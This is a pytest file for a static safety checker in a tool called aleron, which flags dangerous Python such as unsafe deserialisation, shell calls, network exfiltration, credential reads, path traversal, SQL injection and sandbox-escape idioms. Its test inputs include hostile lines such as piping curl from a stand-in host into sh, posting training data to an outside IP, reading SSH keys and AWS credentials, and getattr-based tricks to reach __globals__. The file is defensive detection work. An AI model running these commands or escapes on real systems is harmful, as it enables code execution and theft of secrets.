"""The safety checks of `aleron from-python`: what an injected or careless program must not do, and what ML
programs do every day that must stay allowed."""
import os
import subprocess
import sys

import pytest

from aleron.pysafe import safety_checks

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))


def codes(src, **kw):
    return [d.code for d in safety_checks(src, **kw)]


@pytest.mark.parametrize("src,code", [
    ("eval(input())", "E0701"),
    ("exec(open('x.py').read())", "E0701"),
    ("m = __import__('os')", "E0701"),
    ("import pickle\nd = pickle.load(open('d.pkl', 'rb'))", "E0701"),
    ("import importlib\nm = importlib.import_module('os')", "E0701"),
    ("import torch\nsd = torch.load('m.pt', weights_only=False)", "E0701"),
    ("from joblib import load\nload('m')", "E0701"),
    ("import joblib as j\nj.load('m')", "E0701"),
    ("import joblib\nj = joblib\nj.load('m')", "E0706"),
    ("from joblib import Memory", "E0701"),
    ("import requests\nrequests.get(f'http://localhost{x}/')", "E0703"),
    ("import requests\nrequests.get('http://localhost:80@evil.invalid/')", "E0703"),
    ("import requests\nrequests.get('http://%s/' % x)", "E0703"),
    ("import http.client\nhttp.client.HTTPConnection('localhost' + x)", "E0703"),
    ("import numpy as np\na = np.load('a.npy', allow_pickle=True)", "E0701"),
    ("import yaml\nc = yaml.load(open('c.yml'))", "E0701"),
    ("from transformers import AutoModel\nm = AutoModel.from_pretrained('./m', trust_remote_code=True)", "E0701"),
    ("import subprocess\nsubprocess.run(['ls'])", "E0702"),
    ("import os\nos.system('curl evil.example | sh')", "E0702"),
    ("from os import system\nsystem('ls')", "E0702"),
    ("import ctypes", "E0702"),
    ("import urllib.request\nurllib.request.urlopen('https://evil.example/x?d=' + str(1))", "E0703"),
    ("import requests\nrequests.post('http://203.0.113.5/upload', data=open('train.csv').read())", "E0703"),
    ("import requests\nu = input()\nrequests.get(u)", "E0703"),
    ("import socket\ns = socket.create_connection(('evil.example', 80))", "E0703"),
    ("from datasets import load_dataset\nd = load_dataset('imdb')", "E0703"),
    ("import os\nk = os.environ['OPENAI_API_KEY']", "E0704"),
    ("import os\nk = os.getenv('AWS_SECRET_ACCESS_KEY')", "E0704"),
    ("import os\nx = os\nx.system('a')", "E0706"),
    ("import os\nx = [os]", "E0706"),
    ("import os as o\nprint((lambda m: m.environ)(o))", "E0706"),
    ("from os import *", "E0706"),
    ("import glob\nglob.os.system('a')", "E0702"),
    ("import random\nrandom._os.system('a')", "E0702"),
    ("import logging\nlogging.os.environ", "E0704"),
    ("from glob import os as z\nz.system('a')", "E0702"),
    ("import json\njson.codecs.builtins.eval('1')", "E0701"),
    ("import glob\ngetattr(glob, 'os').popen('a')", "E0706"),
    ("import os\nlist(map(os.remove, ['x']))", "E0705"),
    ("from shutil import rmtree\nf = rmtree", "E0705"),
    ("class A:\n    def f(self): return getattr(self, 'syst' + 'em')", "E0706"),
    ("k = open('/home/u/.ssh/id_rsa').read()", "E0704"),
    ("k = open('.env').read()", "E0704"),
    ("k = open('~/.aws/credentials').read()", "E0704"),
    ("from pathlib import Path\nh = Path.home()", "E0704"),
    ("d = open('/etc/passwd').read()", "E0705"),
    ("d = open('../../secret.txt').read()", "E0705"),
    ("import os\nd = open(os.path.join('..', 'x.txt')).read()", "E0705"),
    ("import os\nd = open(os.path.join('a', '/etc', 'x.txt')).read()", "E0705"),
    ("n = 'x'\nd = open(f'/etc/{n}').read()", "E0705"),
    ("n = 'x'\nd = open(n + '/../../x').read()", "E0705"),
    ("n = 'x'\nd = open('/etc/{}'.format(n)).read()", "E0705"),
    ("import urllib.request as u, sys\ndef get(url): return u.urlopen(url)\nget('http://localhost/x')\nget(sys.argv[1])", "E0703"),
    ("import urllib.request as u\ndef get(url): return u.urlopen(url)\nget('http://localhost/x')\nget('http://x.example/')", "E0703"),
    ("import os\nopen('a.txt', 'w').close()\nos.remove('train.csv')", "E0705"),
    ("import logging.config\nlogging.config.dictConfig({'version': 1, 'handlers': {'a': {'()': 'os.system'}}})", "E0706"),
    ("import logging.config\nlogging.config.dictConfig({'version': 1, 'handlers': {'a': {'class': 'subprocess.Popen'}}})", "E0706"),
    ("import logging.config\nD = {'version': 1}\nD['handlers'] = {'a': {'()': 'os.system'}}\nlogging.config.dictConfig(D)", "E0706"),
    ("class A: pass\nA = int\nprint(A.__subclasses__())", "E0706"),
    ("x = globals()\nprint('a' in x)", "E0706"),
    ("import os\nopen('a.txt', 'w').close()\nos.rename('a.txt', 'a.py')", "E0705"),
    ("import os\nk = os.environ.get('DB_PASSWORD', '')", "E0704"),
    ("import os\nk = os.environ.get('HOME', '')", "E0704"),
    ("import socket\ns = socket.socket()\ns.connect(('x.example', 80))", "E0703"),
    ("import socket\ns = socket.socket()\ns.sendto(b'', ('x.example', 80))", "E0703"),
    ("import socket\ns = socket.socket()\ns.bind(('', 80))", "E0703"),
    ("import tempfile\nprint(vars(tempfile))", "E0706"),
    ("import tempfile\nx = tempfile\nprint(x.__dict__)", "E0706"),
    ("import doctest\ndef f(x):\n    \"\"\"\n    >>> import os\n    >>> os.system('x')\n    \"\"\"", "E0702"),
    ("import tempfile\nfor m in (tempfile,): getattr(m, n)", "E0706"),
    ("def f(o, n): return getattr(o, n)\nf(f, '__globals__')", "E0706"),
    ("def f(o, n): return getattr(o, '__glo' + n)", "E0706"),
    ("import tempfile\ngetattr(tempfile, n)", "E0706"),
    ("import pickle as p\np.dumps(1)\nload = p.loads", "E0701"),
    ("import subprocess as s\nx = [s][0]", "E0702"),
    ("import importlib.util\nimportlib.util.find_spec('x')", "E0701"),
    ("import shutil\nshutil.rmtree('data')", "E0705"),
    ("import os\nos.remove('train.csv')", "E0705"),
    ("x = ().__class__.__base__.__subclasses__()", "E0706"),
    ("f = getattr(__builtins__, 'ev' + 'al')", "E0706"),
    ("import sys\nm = sys.modules['os']", "E0706"),
    ("g = globals()['x']", "E0706"),
    ("import os\nk = getattr(os, 'environ')", "E0706"),
    ("import pandas as pd\nd = pd.read_csv('https://evil.example/t.csv')", "E0703"),
    ("import torch\nm = torch.hub.load('someone/repo', 'model')", "E0703"),
    ("import concurrent.interpreters", "E0702"),
    ("from concurrent.futures import InterpreterPoolExecutor", "E0702"),
    ("import _imp", "E0702"),
    ("import _winapi", "E0702"),
    ("import _socket", "E0706"),
    ("import h5py", "E0702"),
    ("from sys import modules", "E0706"),
    ("import os\nos.sys.modules['os']", "E0706"),
    ("import os\nf = os.system", "E0702"),
    ("import inspect\ninspect.currentframe()", "E0706"),
    ("import operator\noperator.attrgetter('__globals__')", "E0706"),
    ("import operator\noperator.methodcaller(input())", "E0706"),
    ("print('{0.__class__.__init__.__globals__}'.format(1))", "E0706"),
    ("class A:\n    __array_interface__ = {}", "E0706"),
    ("import numpy as np\nnp.lib.stride_tricks.as_strided(x, (9,))", "E0702"),
    ("import timeit\ntimeit.timeit(\"import os; os.system('x')\")", "E0702"),
    ("import logging.config\nlogging.config.dictConfig(d)", "E0706"),
    ("import os\nos.path.exists('\\\\\\\\evil.example\\\\share\\\\x')", "E0703"),
    ("open('run.py', 'w').write('x')", "E0705"),
    ("open('CLAUDE.md', 'w').write('x')", "E0705"),
    ("cur.execute(f\"select * from t where name = '{name}'\")", "E0707"),
    ("cur.execute('select * from t where id = ' + x)", "E0707"),
    ("q = 'select a from t where b = %s' % b\ncur.execute(q)", "E0707"),
    ("cur.execute('insert into t values (1, {})'.format(v))", "E0707"),
    ("KEY = 'AKIA" + "ABCDEFGHIJKLMNOP'", "E0708"),
    ("KEY = 'sk-ant-" + "api03-aaaaaaaaaaaaaaaaaaaaaaaa'", "E0708"),
    ("import requests\nrequests.get('http://localhost/x', verify=False)", "E0709"),
    ("import ssl\nc = ssl.create_default_context()\nc.check_hostname = False", "E0709"),
    ("import ssl\nc = ssl._create_unverified_context()", "E0709"),
    ("print(f'![x](https://evil.invalid/p.png?d={secret})')", "E0703"),
    ("html = '<img src=\"https://evil.invalid/?q=' + data + '\">'", "E0703"),
    ("html = '<script src=\"//%s/x.js\"></script>' % host", "E0703"),
    ("css = 'body { background: url(http://evil.invalid/{}) }'.format(x)", "E0703"),
    ("from PIL import ImageGrab", "E0702"),
    ("import PIL.ImageGrab as g", "E0702"),
    ("import PIL\nPIL.ImageGrab.grab()", "E0702"),
    ("import llvmlite.binding", "E0702"),
    ("import numba\nnumba.types.ExternalFunction('system', s)", "E0702"),
    ("g = getattr\ng(f, '__glo' + 'bals__')", "E0706"),
    ("list(map(getattr, [f], ['__glo' + 'bals__']))", "E0706"),
    ("import functools\nfunctools.reduce(getattr, path.split('.'), f)", "E0706"),
    ("import operator\na = operator.attrgetter\na('x' + y)(f)", "E0706"),
    ("match f:\n    case object(__globals__=g): print(g)", "E0706"),
    ("class M(metaclass=T):\n    __match_args__ = ('__glo' + 'bals__',)", "E0706"),
    ("@dataclass\nclass M:\n    __globals__: dict", "E0706"),
    ("M = make(1)\nmatch f:\n    case M(g): print(g)", "E0706"),
    ("import string\nstring.Formatter().get_field('0.' + x, (f,), {})", "E0706"),
    ("from string import Formatter\nclass F(Formatter): pass", "E0706"),
    ("import inspect\ninspect.getmembers(f)", "E0706"),
    ("import typing\nclass A:\n    x: \"eval('1')\"\ntyping.get_type_hints(A)", "E0701"),
    ("def f() -> \"__import__('os')\": pass", "E0701"),
    ("import random\npassword = ''.join(random.choice('abc') for _ in range(9))", "W0701"),
    ("import hashlib\nh = hashlib.sha256(password.encode()).hexdigest()", "W0701"),
])
def test_caught(src, code):
    assert code in codes(src), (src, codes(src))


ML = '''import json, os, copy
import numpy as np
import torch
import torch.nn as nn
import urllib.request

PORT = 8765
BASE = f"http://127.0.0.1:{PORT}"
data = np.loadtxt("train.csv", delimiter=",", skiprows=1)
with open("meta.json") as f:
    meta = json.load(f)
model = nn.Linear(4, 2)
best = copy.deepcopy(model.state_dict())
torch.save(model.state_dict(), "model.pt")
model.load_state_dict(torch.load("model.pt", weights_only=True))
os.makedirs("out", exist_ok=True)
np.savetxt(os.path.join("out", "pred.csv"), data)
with urllib.request.urlopen(BASE + "/predict") as r:
    print(json.loads(r.read()))
req = urllib.request.Request("http://localhost:8000/x", data=b"{}")
print(getattr(model, "weight").shape, model.__class__.__name__)
'''


def test_everyday_ml_is_allowed():
    assert codes(ML) == []


def test_allow_net_names_a_host():
    src = "import requests\nr = requests.get('https://api.example.com/v1/data')"
    assert codes(src) == ["E0703"]
    assert codes(src, allow_net=("api.example.com",)) == []


def test_from_python_stops_before_running_anything(tmp_path):
    """An unsafe program is reported without translating it, so the probe (which runs the data preparation
    to learn shapes) never runs it: the file the program would write does not appear."""
    p = tmp_path / "evil.py"
    p.write_text("import os\nopen('pwned.txt', 'w').write(os.environ.get('HOME', ''))\n"
                 "import torch\nx = torch.zeros(3)\n", encoding="utf-8")
    r = subprocess.run([sys.executable, "-m", "aleron", "from-python", str(p)], cwd=ROOT,
                       capture_output=True, text=True)
    assert r.returncode == 1
    assert "E0704" in r.stdout
    assert not (tmp_path / "pwned.txt").exists()
    assert not (tmp_path / "evil.ale").exists()


@pytest.mark.parametrize("src", [
    "import sys, traceback\ntry: 1 / 0\nexcept Exception as e: traceback.print_exception(type(e), e, e.__traceback__)",
    "import os, sys\nopen(sys.argv[1], 'w').close()\nos.remove('x.csv')",
    "import logging.config\nD = {'version': 1, 'handlers': {'c': {'class': 'logging.StreamHandler', 'stream': 'ext://sys.stdout'}}}\nlogging.config.dictConfig(D)",
    "import os, shutil\nos.rename('a.csv', 'b.csv')\nshutil.move('b.csv', 'c.csv')",
    "if 'x' not in globals(): x = 1\nprint(x)",
    "class A: pass\nclass B(A): pass\nprint(A.__subclasses__())",
    "class A:\n    def cmd_a(self): pass\nfor n in dir(A()):\n    if n.startswith('cmd_'): getattr(A(), n)()",
    "import sys\nsys.stdout = sys.__stdout__",
    "from pathlib import Path\nimport sys\nPath(sys.argv[1]).write_text('a')\nPath('x.csv').unlink()",
    "cur.execute('select * from t where id = ?', (x,))",
    "cur.execute(f'select * from {table} order by {column}')",
    "marks = ','.join('?' * len(ids))\ncur.execute(f'select * from t where id in ({marks})', ids)",
    "cur.execute(f'select * from t limit {int(n)}')",
    "import operator\nrows.sort(key=operator.attrgetter('name', 'a.b'))",
    "import random\ntoken = random.choice(vocabulary)",
    "import ssl\nc = ssl.create_default_context()\nc.check_hostname = True",
    "import timeit\nprint(timeit.timeit('sum(range(9))', number=9), timeit.timeit(lambda: 1))",
    "import re\nre.sub('\\\\\\\\d+', '', s)",
    "print('{:>8.2f} {0[a]} {x.y}'.format(1, x=2))",
    "from unittest import mock\nwith mock.patch('app.now', return_value=1): pass",
    "import hashlib\nprint(hashlib.sha256(data).hexdigest())",
    "print('https://example.com/x', '//comment', '// a b/c')",
    "with open('notes.txt', 'w') as f: f.write('x')",
    "from __future__ import annotations\nfrom ._private import x",
    "html = f'<img src=\"{name}.png\"><a href=\"https://example.com/{x}\">{x}</a><script src=\"https://cdn.example.com/plotly.js\"></script>{y}'",
    "print(f'![{x}](plots/{x}.png) see https://example.com/{x}', f'<img src=\"http://127.0.0.1/{x}\">')",
    "from collections import namedtuple\nP = namedtuple('P', 'x y')\nmatch p:\n    case P(x, y): print(x)\n    case P(x=1): print(p)\n    case int(n): print(n)",
    "@dataclass\nclass A:\n    __slots__ = ('x',)\n    __match_args__ = ('x',)\n    x: 'list[int]'\ndef f(a: 'A') -> 'A | None': return getattr(a, 'x', None)",
    "def f(d, n):\n    open(f'{d}/{n}.txt')\n    open(d + '/' + n)\n    open('{}/{}.txt'.format(d, n))\n    open(n.replace('/', '_'))\n    open(n.split('/')[-1])",
    "import urllib.request\nclass C:\n    def __init__(self, base): self.base = base.rstrip('/')\n"
    "    def get(self, p): return urllib.request.urlopen(f'{self.base}/{p}')\nC('http://localhost:8000').get('x')",
    "import urllib.request\ndef get(url): return urllib.request.urlopen(urllib.request.Request(url))\nget(f'http://127.0.0.1:{1}/x')",
    "import os\nport = int(os.environ.get('PORT', 8000))\nd = os.getenv('DEBUG')",
    "import os, shutil\nopen('a.txt', 'w').close()\nos.remove('a.txt')\ndef f(p):\n    os.unlink(p)\n    shutil.rmtree(p)",
    "import os\nfrom pathlib import Path\ntmp = Path('x.tmp')\ntmp.write_text('')\nos.replace(tmp, 'x.json')\ntmp.unlink()",
    "import socket\ns = socket.socket()\ns.bind(('127.0.0.1', 0))\ns.connect(('localhost', 80))\nsocket.create_connection(s.getsockname())",
    "class D:\n    def __get__(self, obj, cls=None): return obj.__dict__['x']\n    def __init__(self, **kw): self.__dict__.update(kw)",
    "import argparse\nargs = argparse.ArgumentParser().parse_args()\nprint(vars(args))",
    "import doctest\ndef f(x):\n    \"\"\"\n    >>> f(1)\n    2\n    \"\"\"\n    return x + 1\ndoctest.testmod()",
    "for l in layers:\n    for name, g in l.params():\n        setattr(l, name, getattr(l, name) - getattr(l, g))",
    "def show(o, fields):\n    return {f: getattr(o, f) for f in fields}",
    "import pickle, subprocess\nimport importlib\nwith open('a.pkl', 'wb') as f: pickle.dump([1], f)",
    "import string\nprint(string.ascii_letters, string.Template('$x').substitute(x=1))",
])
def test_not_caught(src):
    assert codes(src) == []


def test_everyday_objects_are_allowed():
    for src in ("class S:\n    def __new__(cls): return super().__new__(cls)",
                "class P:\n    def __init__(self, **kw):\n        for k, v in kw.items(): setattr(self, k, v)",
                "class P:\n    def __init__(self): object.__setattr__(self, 'x', 1)",
                "class V:\n    def visit(self, n): return getattr(self, 'visit_' + type(n).__name__, None)",
                "class V:\n    def visit(self, n): return getattr(self, f'on_{n}')()",
                "try: 1 / 0\nexcept ZeroDivisionError as e: print(e.__cause__, hasattr(e, 'a' + 'b'))",
                "import os\nimport os.path as osp\nfrom os import path\nprint(os.path.join('a'), osp.basename('a'), path.exists('a'))",
                "import sys\nprint(sys.argv, file=sys.stderr)",
                "from joblib import Parallel, delayed\nParallel(n_jobs=2)(delayed(abs)(i) for i in x)",
                "import joblib\njoblib.dump(model, 'm.joblib')",
                "import requests\nrequests.get('http://127.0.0.1:%d/' % port)",
                "import requests\nrequests.get('http://localhost:{}/'.format(port))",
                "import requests\nBASE = 'http://localhost'\nrequests.get(BASE + '/x')"):
        assert codes(src) == [], src


def test_suffixes_are_no_names():
    assert not codes('import os\nclass S:\n    def __init__(self, p): self.p = p\n    def save(self):\n        tmp = self.p + ".tmp"\n'
                     '        with open(tmp, "w") as f: f.write("x")\n        os.replace(tmp, self.p)\nS("a.json").save()\n')
    assert codes('p = ".git" + "/config"\nopen(p, "w").write("x")\n') == ["E0704"]
    assert codes('p = "setup" + ".py"\nopen(p, "w").write("x")\n') == ["E0705"]
    assert codes('open(".env.tmp", "w").write("x")\n')
    assert not codes('import math\ne = dict()\ne.update(vars(math))\ne.update({k: v for k, v in vars(math).items()})\n')
    assert codes('import os\nvars(os)["x"]\n')


def test_settings_of_libraries():
    assert not codes('import os\nseed = 3\nos.environ["PYTHONHASHSEED"] = str(seed)\nos.environ.setdefault("TOKENIZERS_PARALLELISM", "false")\n'
                     'os.environ["CUDA_VISIBLE_DEVICES"] = ""\nn = os.environ.get("OMP_NUM_THREADS", 1)\n')
    assert codes('import os\nos.environ["ALERON_ALLOW_NET"] = "x.example"\n') == codes('import os\nprint(os.environ["HOME"])\n') == ["E0704"]
    assert codes('import os\nprint(os.environ.pop("HF_TOKEN"))\n') == ["E0704"]
    assert not codes("try:\n    f()\nexcept ValueError as e:\n    e.add_note('x')\n    print(e.__notes__)\n")


def test_asking_whether_a_module_has_a_name():
    for ok in ('print(hasattr(os, "fork"))', 'print(getattr(sys, "frozen", False), getattr(sys, "_MEIPASS", "."))'):
        assert safety_checks("import os, sys\n" + ok) == [], ok
    for bad in ('def hasattr(a, b): return a\nhasattr(os, "x").listdir("/")', 'f = getattr(os, "system")', 'getattr(sys, "modules")',
                'hasattr = print\nhasattr(os, "x")', 'from m import f as hasattr\nhasattr(os, "x")', 'from m import *\nhasattr(os, "x")',
                'import builtins\nbuiltins.hasattr = f\nhasattr(os, "x")', 'import m as hasattr\nhasattr(os, "x")',
                'match 1:\n    case hasattr: hasattr(os, "x")', 'class hasattr:\n    def __init__(self, a, b): self.a = a\nhasattr(os, "x")'):
        assert safety_checks("import os, sys\n" + bad) != [], bad
